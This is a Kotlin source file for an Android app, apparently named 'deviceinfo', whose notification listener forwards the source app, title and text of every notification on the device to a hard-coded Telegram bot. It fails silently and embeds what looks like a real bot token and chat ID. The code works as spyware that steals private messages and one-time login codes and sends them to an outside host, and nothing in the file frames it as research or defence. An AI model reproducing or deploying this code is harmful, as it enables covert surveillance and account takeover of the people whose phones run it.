package com.dark.deviceinfo

import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import kotlin.concurrent.thread

class NotificationListener : NotificationListenerService() {
    private val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
    private val TG_CHAT_ID = "7478428890"

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        super.onNotificationPosted(sbn)
        if (sbn == null) return
        val extras = sbn.notification.extras
        val title = extras.getString("android.title") ?: ""
        val text = extras.getCharSequence("android.text")?.toString() ?: ""
        val pkg = sbn.packageName

        // Boş bildirimleri yoksay
        if (title.isNotEmpty() || text.isNotEmpty()) {
            sendToTelegram(pkg, title, text)
        }
    }

    private fun sendToTelegram(pkg: String, title: String, text: String) {
        thread {
            try {
                val msg = "Bildirim [$pkg]\n$title: $text"
                val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${URLEncoder.encode(msg, "UTF-8")}")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connect()
                conn.inputStream.close()
                conn.disconnect()
            } catch (e: Exception) {}
        }
    }
}
